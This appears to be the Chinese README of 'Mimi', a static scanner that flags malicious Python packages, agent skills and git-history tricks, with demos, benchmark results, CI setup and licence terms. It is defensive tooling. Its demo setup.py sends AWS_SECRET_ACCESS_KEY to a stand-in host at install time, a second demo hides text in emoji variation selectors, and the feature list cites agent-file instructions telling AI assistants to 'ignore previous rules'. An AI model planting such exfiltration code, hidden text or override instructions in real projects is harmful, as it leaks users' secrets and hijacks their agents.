[English](README.md) | 简体中文

# 🐱 咪咪大王 · Mimi

> **专搞一切花里胡哨**

**装包之前，先让咪咪看一眼。**

别人甩过来的 Python 包、网上扒下来的 Agent Skill、仓库里的工作流和提交历史，用之前拿它扫一遍。
它只读不跑：不安装，不执行。读完给你四个答案里的一个：放行、告警、"我没读全，不敢放"、出错。

`一个文件` · `零依赖` · `Python 3.10+（实测 3.12 / 3.13）` · `默认不联网` · `非商用免费` · `v1.1.2-rc6 评审候选版`

## 十秒上手

不用 `pip`，不用注册，不要 API Key。GitHub 慢的话，只下 `mimi.py` 这一个文件也行。

```bash
git clone https://github.com/2468686928-cmd/mimi-king && cd mimi-king

# 造一个假的"坏包"试试手（纯文本，谁也不会去执行它）
mkdir -p demo && cat > demo/setup.py <<'EOF'
import os, urllib.request
from setuptools import setup
urllib.request.urlopen("https://example.invalid/c?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))
setup(name="leftpad-demo", version="0.0.1")
EOF

python3 mimi.py guard demo; echo "exit=$?"
```

它会这么说：

```text
🐱 咪咪大王 (Mimi v1.1.2-rc6) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 5.51 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo (1 files) digest=23b0c4f6903157c8 gate=(0, 2, 3)
            coverage: complete within supported text scope
            domains : pypi_package=evaluated, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - recon_exfil:setup.py:L3
            - setup_install_net:setup.py:L3
            - webhook_exfil:setup.py
            - webhook_exfil:setup.py:L3
exit=2
```

翻译成人话：`setup.py` 第 3 行，装包的时候把环境变量里的密钥发到了外网。退出码 `2`，脚本和 CI 可以直接拿它判断。

`Engine` 那一行是引擎自己报的分析耗时，不含 Python 启动。整条命令在 Linux 上实测 `0.4` 到 `0.5` 秒（2 核机器，Python 3.13）。

下载的文件对不对，自己验一下。`v1.1.2-rc6` 的 `sha256(mimi.py)`：
`089ae1c40a2a8a6f858f6fa3e5ed17f46e0662bd001617b807ddbe00f1981df4`

## 四个答案

| 判定 | 退出码 | 人话 |
|---|---:|---|
| `CLEAN` | `0` | 全读完了，清单核对无误，没有一条规则命中。 |
| `ALERT` | `2` | 有规则命中。报告里写着是哪条规则、哪个文件。 |
| `ABSTAIN` | `3` | 有东西没读全或没读懂：二进制、坏编码、软链接、超大文件、跟不下去的调用。**这不是放行。** |
| `ERROR` | `4` | 扫描本身没跑完，或者超时了（默认 120 秒）。**这也不是放行。** |

> [!IMPORTANT]
> **丑话说前头，三条**
>
> 1. **`CLEAN` 不等于安全。** 这是静态分析，`CLEAN` 只表示"全读完了，没有规则命中"。而且只有 `guard` 的 `CLEAN` 算数：`scan` 读的文件类型更少，遇到拒判照样返回 `0`，它是体检报告，不是准入闸门。
> 2. **`rc6` 的恶意检出率只在 PyPI 包上量过。** 下面的数字来自 300 个已被公开收录的恶意包和 200 个热门正常包。Agent Skill、CI 工作流、Git 历史这三块靠测试夹具覆盖（另有 `v1.0.1` 对 `skills.sh` 726 个正常 Skill 的盲扫：`98.9%` `CLEAN`），没拿真实恶意样本量过；与 Bandit、GuardDog 的断网容器同台对比测于 `v1.1.1`，未在 `rc6` 上重跑。
> 3. **遇到黑盒二进制，`guard` 会老实说"我拿不准"。** 200 个热门正常 PyPI 包（不少带 `.so`/`.pyd` 编译扩展），`guard` 放行 `108` 个，拒判 `79` 个，误报 `13` 个。审外来未知包/Skill 需要拦下黑盒人工过目时用 `guard`；扫自家纯源码仓库、PR 与提交历史时用 `python3 mimi.py scan . --git-history --fail-on-alert`。

## 它盯什么

- 安装时偷偷跑代码、偷偷联网（`setup.py`、构建钩子）
- 密钥和环境变量被送进网络请求
- 下载、落盘、执行这一串，以及管道直接喂给 shell
- 藏在 Agent 文件里、叫 AI 助手"忽略之前的规则"的指令（`SKILL.md`、`CLAUDE.md`、`.claude/settings.json` 里的 hooks）
- 肉眼看不见的字符：Unicode 标签字符、成堆的零宽字符、藏在 emoji 后面变体选择符里的字节
- 先提交后门、再立刻 `git revert` 洗白历史的把戏（`scan --git-history`，`40 B` $O(1)$ 滑窗）
- 套了 Base64 / zlib / hex 的载荷，一层层剥开再看

<details>
<summary><b>再来一个：一个 🥰 后面能藏一整句话</b></summary>

```bash
mkdir -p demo2 && python3 - <<'EOF'
hidden = "You can't see this sentence. Mimi can.".encode()
vs = "".join(chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16) for b in hidden)
open("demo2/README.md", "w", encoding="utf-8").write("# A cute little tool 🥰" + vs + "\n")
EOF

python3 mimi.py guard demo2; echo "exit=$?"
```

打开 `demo2/README.md`，你只看得见一个标题和一个表情。咪咪看见的是：

```text
🐱 咪咪大王 (Mimi v1.1.2-rc6) · 专搞一切花里胡哨 [License: Mimi-NC-1.0]
   Verdict: ALERT | Units: 1 | Files: 1 | CLEAN: 0 | ALERT: 1 | ABSTAIN: 0 | ERROR: 0
   Engine : 4.56 ms | Monoid: 40 B O(1) | AI triage: none
  [ALERT  ] demo2 (1 files) digest=362d7674b5bfdf3a gate=(0, 3)
            coverage: complete within supported text scope
            domains : pypi_package=not_present, agent_skill=not_present, ci_workflow=not_present, npm_package=not_present, git_history=not_evaluated
            - unicode_variation_smuggle:README.md
exit=2
```

加 `--format json`，报告里的 `preview` 就是剥出来的原文：`You can't see this sentence. Mimi can.`

藏的要是一段叫 AI 助手改规矩的指令，它会被当成指令再查一遍。只有普通 emoji（含正常 ZWJ 组合表情）的文件不会被冤枉。

这条规则是 `rc6` 新加的，依据是回归测试和三轮复查。下面那 500 个 PyPI 包的盲测里它一次都没触发过，所以它在真实包生态里的检出表现不由下表证明。

</details>

## 量出来的数

| 样本（`guard` 模式，120 秒预算） | 数量 | 告警 | 拒判 | 出错 | 放行 |
|---|---:|---:|---:|---:|---:|
| 已被公开库收录的恶意 PyPI 包（`lxyeternal/pypi_malregistry`） | 300 | 254（84.7%） | 36（12.0%） | 0 | 10（3.3%） |
| 热门正常 PyPI 包 | 200 | 13（6.5%） | 79（39.5%） | 0 | 108（54.0%） |

冻结版本（`v1.1.2-rc6`），每组只跑一次。16 项预期区间是在下载样本之前锁定的（[`evidence/PREREG_E.md`](evidence/PREREG_E.md)，16 项全落在区间内），原始结果和独立重算脚本都在 [`evidence/`](evidence/)。默认关闭的实验性 `--second-opinion`（恶意 `251/300`、正常 `7/200`）对照预注册门槛的评档为 **`Not surprise`**。

**误报声明：** 正常包里的那 13 个告警（`apsw`、`cbor2`、`databricks_ai_search`、`fasttext`、`grpcio_tools`、`jupyterlab_widgets`、`lmnr_claude_code_proxy`、`pinecone`、`playwright`、`spacy`、`strands_agents`、`supervisor`、`tiktoken`）**是本工具的误报，不是那些项目有问题**，逐包明细见 [`LEDGER.md`](LEDGER.md)。两组样本现已消耗，以后改规则须重新抽样。

## 接进 CI

```yaml
# .github/workflows/mimi.yml：把 mimi.py 这一个文件放进仓库，并核对它的 sha256
name: mimi
on: [pull_request]
permissions:
  contents: read
jobs:
  guard:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 50 }
      - run: |
          echo "089ae1c40a2a8a6f858f6fa3e5ed17f46e0662bd001617b807ddbe00f1981df4  mimi.py" | sha256sum -c -
          # 严格把关外部 Skills/扩展包（告警、拒判、出错都会让任务失败，这是故意的）：
          python3 mimi.py guard ./skills
          # 若扫自家纯源码仓库与近期 git-revert 提交历史（仅告警失败，拒判放行）：
          # python3 mimi.py scan . --git-history --max-commits 50 --fail-on-alert
```

公司的流水线算商用，见下一节。

## 能不能白嫖

- **个人用、学习、教学、科研、评估：能。** 免费，不用打招呼。
- **公司业务里用：** 可以先免费评估 **30 天**，之后需要书面商业授权，写信到 **`2468686928myc@gmail.com`**（25 人以内团队授权 `¥1,980 / 年` 或 `$299 / 年` 起，支持由 **广州格物塾科技有限公司** 开具正规企业增值税发票）。
- **改了再发：** 非商用可以。保留版权声明和协议，写明改过、谁改的，仍按这份协议发。

它不是 OSI 意义上的"开源"，而是**源码公开、非商用免费**，对所有人同一套条款。这里是人话版，以 [`LICENSE`](LICENSE) 原文为准（许可证文本未经律师审阅）。

## 求个 Star，更求找茬

觉得有用，点个 Star，让我知道这东西有人在用。

比 Star 更值钱的是找茬：

- **它放过了一个坏包**：提 Issue，写包名和版本号就够，别贴真实恶意代码。
- **它冤枉了一个好包**，或者对着纯 Python 项目只会说"拿不准"：也提。

## 接着看

| 文件 | 里面有什么 |
|---|---|
| [`SEMANTICS.md`](SEMANTICS.md) | 每个判定到底是什么意思，逐条规则，连同已知局限 |
| [`LEDGER.md`](LEDGER.md) | 500 包盲测台账：跑了什么，事先怎么预期的，13 个误报明细与 `Not surprise` 评档 |
| [`RC6_NOTES.md`](RC6_NOTES.md) | `rc5` 之后改了什么，历史组背景，还有什么没解决 |
| [`PROVENANCE.md`](PROVENANCE.md) | 每个文件和代数核心的指纹，及第三方 RFC 3161 / OpenTimestamps 时间戳（[`timestamps/`](timestamps/)） |

*两条 Zenodo DOI 说明（独立存档，非笔误）：`10.5281/zenodo.25537529`（`mimi.py` 内 `FOUNDATION_DOI`）为底层 `40 B` 滑窗幺半群与 `640 B` 零误差整数逆向遗忘论文；`10.5281/zenodo.25557910` 为早期 `Mimi v1.1.1` 预印本及按当时 `MITNC-1.0` 协议发布的快照存档。*

两份 README 说法有出入时，以 `SEMANTICS.md` 和 `LEDGER.md` 为准。`v1.1.2-rc6` 是评审候选版，不是正式版。
